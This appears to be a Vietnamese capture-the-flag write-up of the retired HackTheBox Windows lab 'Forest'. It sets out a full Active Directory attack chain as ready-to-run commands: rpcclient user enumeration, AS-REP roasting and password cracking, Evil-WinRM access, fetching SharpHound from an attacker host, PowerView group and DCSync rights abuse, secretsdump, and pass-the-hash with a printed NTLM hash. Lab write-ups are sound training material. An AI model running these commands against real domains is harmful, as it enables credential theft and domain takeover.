# Forest

- **Loại:** Machine
- **OS:** Windows
- **Độ khó:** Easy
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap + rpcclient (Enum users)` → `AS-REP Roasting (svc-alfresco)` → `Evil-WinRM` → `BloodHound (Account Operators → Exchange Windows Permissions → WriteDacl)` → `Cấp quyền DCSync` → `secretsdump (Administrator NTLM hash)` → `Pass-the-Hash (SYSTEM/Admin)`

---

# 1. Reconnaissance

## 1.1 Nmap

Quét cổng và dịch vụ trên Domain Controller (`htb.local`):

```bash
sudo nmap -sC -sV -oA nmap/forest 10.129.11.45
```

![nmap-scan](images/nmap-scan.png)

## 1.2 Enumerate Users với rpcclient

Sử dụng null session qua `rpcclient` để liệt kê toàn bộ user trong domain và lưu vào `full_users.txt`:

```bash
rpcclient -U "" -N 10.129.11.45 -c "enumdomusers" | awk -F'[' '{print $2}' | awk -F']' '{print $1}' > full_users.txt
```

![rpcclient-enumdomusers](images/rpcclient-enumdomusers.png)

# 2. Initial Access

## 2.1 AS-REP Roasting

Kiểm tra các tài khoản không yêu cầu Kerberos Pre-Authentication bằng `impacket-GetNPUsers`:

```bash
impacket-GetNPUsers htb.local/ -usersfile full_users.txt -format hashcat -dc-ip 10.129.11.45 -no-pass
```

![getnpusers-asrep](images/getnpusers-asrep.png)

Bẻ khóa hash thu được bằng `john` với wordlist `rockyou.txt`:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

![john-crack](images/john-crack.png)

Thông tin đăng nhập thu được:

```text
svc-alfresco : s3rvice
```

## 2.2 Truy cập qua Evil-WinRM

Do cổng WinRM (`5985`) đang mở, sử dụng `evil-winrm` để đăng nhập với tài khoản `svc-alfresco`:

```bash
evil-winrm -i 10.129.11.45 -u svc-alfresco -p s3rvice
```

![evil-winrm-user](images/evil-winrm-user.png)

# 3. Privilege Escalation

## 3.1 Thu thập dữ liệu Active Directory với SharpHound & BloodHound

Tải và chạy `SharpHound.exe` trên máy mục tiêu để thu thập thông tin phân quyền AD:

```powershell
iwr http://10.10.15.80/SharpHound.exe -OutFile SharpHound.exe
.\SharpHound.exe -c All
```

![sharphound-run](images/sharphound-run.png)

Phân tích đồ thị đường tấn công trong BloodHound:

![bloodhound-path](images/bloodhound-path.png)

Đường tấn công dẫn tới DCSync:

```text
svc-alfresco -> SERVICE ACCOUNTS -> PRIVILEGED IT ACCOUNTS -> ACCOUNT OPERATORS
  --[GenericAll]--> EXCHANGE WINDOWS PERMISSIONS
  --[WriteDacl]--> HTB.LOCAL --[DCSync]--> Administrator (Hash)
```

## 3.2 Thêm quyền DCSync qua PowerView

**Bước 1:** Kiểm tra xác nhận `svc-alfresco` thuộc nhóm `Account Operators`:

```powershell
whoami /groups
```

![whoami-groups](images/whoami-groups.png)

**Bước 2:** Nạp `PowerView.ps1` và thêm `svc-alfresco` vào nhóm `Exchange Windows Permissions`:

```powershell
Import-Module .\PowerView.ps1

Add-DomainGroupMember `
    -Identity "Exchange Windows Permissions" `
    -Members "svc-alfresco"

Get-DomainGroupMember "Exchange Windows Permissions"
```

![exchange-windows-permissions](images/exchange-windows-permissions.png)

Thoát phiên hiện tại và đăng nhập lại để token cập nhật group mới, sau đó cấp quyền `DCSync` cho `svc-alfresco` trên domain `DC=htb,DC=local`:

```powershell
. .\PowerView.ps1

Add-DomainObjectAcl `
    -TargetIdentity "DC=htb,DC=local" `
    -PrincipalIdentity "svc-alfresco" `
    -Rights DCSync -Verbose
```

![add-dcsync-acl](images/add-dcsync-acl.png)

> **Lưu ý:** Trên máy mục tiêu có một **scheduled task chạy mỗi 60 giây** (`revert.ps1`) tự động:
> - Reset lại mật khẩu `svc-alfresco` về `s3rvice`
> - Xóa quyền `DCSync` vừa được cấp
> - Xóa `svc-alfresco` khỏi mọi group (trừ `Service Accounts`)
>
> **Cách khắc phục:** Thực hiện gộp add group và add ACL liên tục trong cùng một phiên Evil-WinRM, không delay.

```powershell
. .\PowerView.ps1
Add-DomainGroupMember -Identity "Exchange Windows Permissions" -Members "svc-alfresco"; $secpass = ConvertTo-SecureString "s3rvice" -AsPlainText -Force; $cred = New-Object System.Management.Automation.PSCredential("htb.local\svc-alfresco", $secpass); Add-DomainObjectAcl -Credential $cred -PrincipalIdentity "svc-alfresco" -TargetIdentity "DC=htb,DC=local" -Rights DCSync
```

## 3.3 DCSync & Pass-the-Hash Administrator

Ngay sau khi cấp quyền thành công, chạy `impacket-secretsdump` để dump NTLM hash của `Administrator`:

```bash
impacket-secretsdump htb.local/svc-alfresco:s3rvice@10.129.11.144 -just-dc-user Administrator
```

![secretsdump-admin](images/secretsdump-admin.png)

Sử dụng hash NTLM thu được để đăng nhập `Administrator` qua Evil-WinRM (Pass-the-Hash):

```bash
evil-winrm -i 10.129.11.144 -u administrator -H 32693b11e6aa90eb43d32c72a07ceea6
```

![evil-winrm-admin-1](images/evil-winrm-admin-1.png)

![evil-winrm-admin-2](images/evil-winrm-admin-2.png)
